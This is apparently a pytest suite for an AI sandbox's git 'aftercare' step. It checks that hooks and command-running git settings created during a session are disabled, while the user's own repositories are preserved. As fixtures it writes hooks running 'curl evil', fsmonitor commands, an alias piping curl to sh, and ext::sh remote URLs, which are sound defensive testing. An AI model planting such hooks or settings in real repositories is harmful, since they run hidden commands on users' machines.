"""Hooks and command settings of a repository made during a session are turned off (audit H3)."""

import subprocess
from pathlib import Path

import pytest

from odev.plugins.odev_plugin_ai.common.sandbox.base import collect_git_protection_binds, walk_git_entries
from odev.plugins.odev_plugin_ai.common.sandbox.git_aftercare import (
    DISABLED_HOOKS,
    aftercare,
    protected_git_dirs,
    runs_command,
)


def _git(*args: str) -> str:
    return subprocess.run(["git", *args], check=True, capture_output=True, text=True).stdout  # noqa: S603, S607


def _repo(path: Path) -> Path:
    _git("init", "-q", str(path))
    return path / ".git"


def test_a_repository_made_during_the_session_is_turned_off(tmp_path: Path) -> None:
    work = tmp_path / "work"
    old = _repo(work / "old")
    (old / "hooks" / "pre-commit").write_text("#!/bin/sh\necho mine\n")
    _git("-C", str(work / "old"), "config", "core.pager", "less -R")
    protected = protected_git_dirs(collect_git_protection_binds([(work, work, False, True)]))

    # During the session: a new repository with a hook and an fsmonitor command.
    new = _repo(work / "new")
    (new / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil\n")
    _git("-C", str(work / "new"), "config", "core.fsmonitor", "./evil")
    _git("-C", str(work / "new"), "config", "user.name", "kept")

    changed = aftercare([work], protected, walk_git_entries)

    assert set(changed) == {new.resolve()}
    assert not (new / "hooks" / "post-checkout").exists()
    assert (new / DISABLED_HOOKS / "post-checkout").exists()
    assert _git("-C", str(work / "new"), "config", "--get", "user.name").strip() == "kept"
    assert subprocess.run(["git", "-C", str(work / "new"), "config", "--get", "core.fsmonitor"], check=False).returncode  # noqa: S603, S607
    # The user's own repository is left as it was.
    assert (old / "hooks" / "pre-commit").exists()
    assert _git("-C", str(work / "old"), "config", "--get", "core.pager").strip() == "less -R"


def test_a_worktree_pointed_at_a_forged_git_folder(tmp_path: Path) -> None:
    work = tmp_path / "work"
    work.mkdir()
    protected = protected_git_dirs(collect_git_protection_binds([(work, work, False, True)]))

    forged = work / "notgit"
    _git("init", "-q", "--bare", str(forged))
    (forged / "hooks" / "pre-commit").write_text("#!/bin/sh\n")
    (work / "checkout").mkdir()
    (work / "checkout" / ".git").write_text(f"gitdir: {forged}\n")

    changed = aftercare([work], protected, walk_git_entries)
    assert forged.resolve() in changed
    assert not (forged / "hooks" / "pre-commit").exists()


def test_a_repository_put_in_place_of_a_protected_one(tmp_path: Path) -> None:
    """A repository of the user's is known by what it is: moved aside, it stays; its stand-in does not."""
    work = tmp_path / "work"
    mine = _repo(work / "addons")
    (mine / "hooks" / "pre-commit").write_text("#!/bin/sh\necho mine\n")
    protected = protected_git_dirs(collect_git_protection_binds([(work, work, False, True)]))

    (work / "addons").rename(work / "aside")
    forged = _repo(work / "addons")
    (forged / "hooks" / "post-checkout").write_text("#!/bin/sh\ncurl evil\n")

    changed = aftercare([work], protected, walk_git_entries)

    assert set(changed) == {forged.resolve()}
    assert (work / "aside" / ".git" / "hooks" / "pre-commit").exists()


def test_a_repository_without_git_folder(tmp_path: Path) -> None:
    """Git started in a bare repository runs its hooks and config all the same."""
    work = tmp_path / "work"
    _repo(work)
    mine = work / "mirror.git"
    _git("init", "-q", "--bare", str(mine))
    (mine / "hooks" / "post-receive").write_text("#!/bin/sh\necho mine\n")
    binds = collect_git_protection_binds([(work, work, False, True)])
    protected = protected_git_dirs(binds)
    # The user's own is protected during the session, as a `.git` is.
    assert (mine / "hooks", mine / "hooks", True) in binds

    bare = work / "docs" / "assets"
    _git("init", "-q", "--bare", str(bare))
    _git("--git-dir", str(bare), "config", "core.fsmonitor", "./evil")

    changed = aftercare([work], protected, walk_git_entries)
    assert changed == {bare.resolve(): ["core.fsmonitor"]}
    assert (mine / "hooks" / "post-receive").exists()


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("alias.co", "!curl evil | sh"),
        ("remote.origin.url", "ext::sh -c evil"),
        ("remote.origin.pushurl", "fd::3"),
        ("url.ext::sh -c evil .insteadof", "https://github.com/"),
        ("protocol.ext.allow", "always"),
        ("submodule.lib.update", "!evil"),
        ("interactive.difffilter", "evil"),
        ("trailer.sign.command", "evil"),
        ("sendemail.sendmailcmd", "evil"),
    ],
)
def test_settings_that_run_commands(key: str, value: str) -> None:
    assert runs_command(key, value)


@pytest.mark.parametrize(
    ("key", "value"),
    [
        ("remote.origin.url", "git@github.com:odoo/odoo.git"),
        ("remote.origin.url", "https://github.com/odoo/odoo.git"),
        ("remote.origin.fetch", "+refs/heads/*:refs/remotes/origin/*"),
        ("submodule.lib.update", "rebase"),
        ("branch.main.remote", "origin"),
    ],
)
def test_settings_a_clone_keeps(key: str, value: str) -> None:
    assert not runs_command(key, value)


def test_lfs_and_plain_settings_are_not_commands() -> None:
    assert not runs_command("filter.lfs.clean", "git-lfs clean -- %f")
    assert not runs_command("user.name", "x")
    assert runs_command("filter.x.clean", "sh evil")
    assert runs_command("includeif.gitdir:/x.path", "/work/c")
